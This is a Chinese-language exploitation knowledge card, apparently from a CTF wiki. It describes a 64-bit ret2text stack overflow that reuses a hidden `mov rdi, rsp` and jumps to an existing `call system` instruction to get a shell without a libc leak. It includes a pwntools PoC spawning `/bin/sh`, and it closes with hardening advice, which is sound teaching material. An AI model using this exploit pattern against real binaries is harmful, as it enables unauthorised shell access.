---
id: binary-pwn-stack-mov-rdi-rsp-system-callsite-ret2text
title: 不泄露 libc 的 64 位栈溢出：利用 vul 里被 F5 隐藏的 mov rdi,rsp 把 rdi 指向输入缓冲区，返回到同程序 call system 指令中间执行 /bin/sh
type: scenario
domain: binary
path: binary/pwn/stack
technique: mov-rdi-rsp-system-callsite-without-libc-leak
tags:
- pwn
- stack-overflow
- rop
- nx
- ret2text
- x86-64
- gadget
- assembly-reading
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1393
  verified_at: '2026-12-19T20:24:49+08:00'
  notes: 已对照原文及图03/04/06/07核对：vul() F5仅见scanf但汇编call __isoc99_scanf后mov rdi,rsp(帧sub rsp,0x2000、缓冲区rbp-0x2000)，doit()汇编mov edi,offset '/bin/cat ok'; call __system(0x400722)，返回到call指令处执行system('/bin/sh')，checksec Partial RELRO/No canary/NX/No PIE与原文一致；原式8192-8填充与按反汇编帧0x2008偏移的差异已在卡内注明；未见出处题目名/flag/远程地址泄漏；原文未给受影响版本未填；未实测
url: /docs/binary/pwn/stack/binary-pwn-stack-mov-rdi-rsp-system-callsite-ret2text/
draft: false
kb_aliases:
- mov rdi, rsp 指向输入缓冲区
- 返回到 call system 指令中间
- 无需泄露 libc 的 ROP
- ret2text call system 调用点
- F5 看不到 mov rdi,rsp
- doit 函数直接 system
---

## 一句话结论

64 位 NX 栈溢出题里程序没导入 `system@plt`、也没法泄露 libc 时，读汇编可发现漏洞函数尾部有一条 `mov rdi, rsp`（把刚读完输入的缓冲区首地址放进 rdi）且程序另有一个函数里写着 `call __system`（如 `doit(): system("/bin/cat 'ok'")`）：把 `"/bin/sh\0"` 放在输入缓冲区开头，溢出返回到那条 `call __system` 指令的地址（跳过它前面的 `mov edi, offset ...` 参数设置），即执行 `system("/bin/sh")` 拿 shell，无需泄露、无需写 .bss。

## 原理

- **为什么能省掉泄露**：常规 ret2libc 需要先泄露 libc 地址再算 `system`；本题二进制里已经有调用 `system` 的现成指令（`doit()` 函数体 `mov edi, offset command; call __system`），但该函数没有被正常流程调用，且它的参数是写死的字符串（`/bin/cat 'ok'`）。关键是把“参数来源”换成攻击者可控的 rdi，并直接返回到 `call __system` 这一条指令（而不是函数入口，从而跳过 `mov edi, offset command`）。
- **rdi 从哪来**：`vul()` 的反汇编在 `call __isoc99_scanf` 之后有一条 `mov rdi, rsp`（随后 `nop; leave; retn`）。此时 `rsp = rbp-0x2000` 正是 `scanf("%s")` 读入的缓冲区首地址，所以这条指令把 **rdi = 输入缓冲区首地址**。随后 `leave` 只改 rsp/rbp，`ret` 只改 rip，rdi 原样保留。
- **为什么 F5 看不出来**：IDA 的 Hex-Rays 把 `vul()` 反编译成 `return __isoc99_scanf("%s", &v1);` 一类简短表达式，`mov rdi, rsp` 不影响 C 语义的返回值，被当作无用指令隐藏掉；只有读汇编（或 ROPgadget 搜 `rdi`）才能看到它。出题人常把关键管线藏在汇编里的这类指令。
- **栈帧与偏移**：`vul` 序言 `push rbp; mov rbp, rsp; sub rsp, 0x2000`，缓冲区位于 `rbp-0x2000`（0x2000 字节）；其后 8 字节是 saved rbp，再 8 字节是返回地址，所以返回地址相对缓冲区首的偏移是 `0x2000 + 8 = 0x2008`（8200）。
- **链的形态**：`payload = b"/bin/sh\x00" + b"A"*(0x2008-8) + p64(call_system_insn)`。`vul` 返回时 `mov rdi,rsp` 已令 rdi 指向缓冲区（`/bin/sh`），`leave; ret` 把控制权交给 `call __system` 指令地址；`call` 压入返回地址后进入 libc `system`，参数 rdi 即 `/bin/sh`。
- **边界**：需要二进制内有现成的 `call system` 指令（或等价 `call` 某个接收 rdi 的 exec 函数）且漏洞函数末尾确实有把缓冲区地址放进 rdi 的指令（`mov rdi,rsp`、`mov rdi,rax` 后接 `call system` 等）；需要有溢出且无 Canary/无 PIE（否则要另泄露基址）；若 `call system` 前的参数设置指令不能被跳过（如参数在调用前一步才写入 rdi）则此招不成立。

## 触发条件

- 64 位 ELF，栈溢出可控返回地址；NX 开启（无 Canary、无 PIE 更佳）。
- 程序内存在未被正常调用但含 `call system`（或其它可用的单参调用）的指令地址；该指令之前的参数设置可被跳过。
- 漏洞函数返回前的汇编把输入缓冲区地址放进了 rdi（`mov rdi, rsp` 或等价）。
- 输入缓冲区首部可放 `"/bin/sh\0"`（字符串在返回时仍有效）。

## 利用步骤

1. `checksec` 确认保护（NX enabled / No canary / No PIE）；IDA 打开目标，F5 看 `vul()` 只有 `scanf("%s", &v1)` 但 `sub rsp, 0x2000` 说明缓冲区 0x2000 字节。
2. **切到汇编**读 `vul` 全貌：`... call __isoc99_scanf; mov rdi, rsp; nop; leave; retn` —— 记下 `mov rdi, rsp` 确认 rdi 指向输入缓冲区。
3. 找现成的 system 调用点：浏览函数列表/交叉引用，发现 `doit()` 的汇编 `mov edi, offset command; call __system`，取 `call __system` 那条指令的地址（不是函数入口）。
4. 计算偏移：缓冲区 0x2000 字节 + saved rbp 8 字节 → 返回地址偏移 0x2008；构造 `b"/bin/sh\x00" + b"A"*(0x2008-8) + p64(call_system_addr)`。
5. `send` 发送（注意 `p.send` 不要 `sendline` 破坏 /bin/sh 后的 NUL 语义；按 scanf %s 会读到空白为止，发送裸 payload 即可），随后 `interactive()` 拿 shell。
6. 若未成功：gdb 断在 `leave`/`ret` 核对 rsp、rdi 与返回地址偏移（确认 saved rbp 的 8 字节是否算对）；确认 `call __system` 地址是 `call` 指令本身而非函数入口。

## PoC

```python
from pwn import *
# vul: 缓冲区 [rbp-0x2000]，随后是 saved rbp(8) 与返回地址(8) -> ret 偏移 0x2008
# vul 尾部: call __isoc99_scanf ; mov rdi, rsp ; nop ; leave ; retn
# 另一函数: mov edi, offset "/bin/cat 'ok'" ; call __system  -> 取 call __system 的地址
call_system = 0x400722        # 换成目标程序 call __system 指令地址
buf = b"/bin/sh\x00" + b"A" * (0x2008 - 8)
buf += p64(call_system)
p = process('./target')
p.recvuntil(b"welcome,plz:")
p.send(buf)
p.interactive()
```

```text
对照出处原式：buf = "/bin/sh\0" + 'A'*(8192-8) 后接 p64(0x400722)
按反汇编帧 sub rsp,0x2000（缓冲 0x2000 + saved rbp 8），返回地址在偏移 0x2008；
构造时建议用 (0x2008-8) 的填充并在 gdb 下核对 saved rbp 槽是否占位。
```

## 变体与关联

- 变体：漏洞函数末尾是 `mov rdi, rax` / `lea rdi, [rbp-0x...]` 等把缓冲区指针放进 rdi 的指令，同样可接 `call system` 调用点；若有 `pop rdi; ret` 也可走正常 `pop rdi; ret; call system` 短链。
- 变体：没有现成 `call system` 时可找 `call execve`/`call system@plt` 等；若只能返回到函数入口则需先 `pop rdi` 之类的 gadget。
- 关联：[[binary-pwn-rop-mov-rsp-rdi-jmp-r13-system]]（同为“mov rsp,rdi 型 thunk 直接 call system、不泄 libc”：该卡是自定义函数 `mov rsp,rdi; jmp *r13` + `pop r13` gadget，本卡是漏洞函数尾 `mov rdi,rsp` + 直接返回到另一函数的 `call system` 指令）、[[binary-pwn-stack-ret2libc]]（有泄露时的通用 ret2libc 流程）、[[binary-pwn-stack-ret2libc-no-binsh-gets-bss-two-stage]]（需写 /bin/sh 到 .bss 的两阶段链）、[[binary-pwn-stack-puts-leak-null-truncation-newline-replace-multi-recv]]（同篇另一技巧：puts 泄露的截断处理）。
- 边界：PIE/Canary 开启时需先泄露；`mov rdi,rsp` 若被编译器优化掉则此法失效；`call system` 指令地址随编译变化，需现场在 IDA/gdb 里取。

## 检测与防御

- 该手法针对教学类二进制；防御视角：确保 `vul` 这类带溢出点的函数不残留把缓冲区指针写进 rdi 的死指令（编译优化/去掉无用赋值）、不保留含 `system` 调用的未用函数。
- 加固：开启 PIE、Canary、Full RELRO；避免在二进制中链接/保留未使用的 `system` 调用；输入长度校验与安全函数（fgets）替代 `scanf("%s")`/`gets`。
- 审计提示：反汇编比对 F5 反编译，留意“F5 看不到的寄存器赋值”和未引用但含危险 call 的函数，这类隐藏管线就是利用入口。
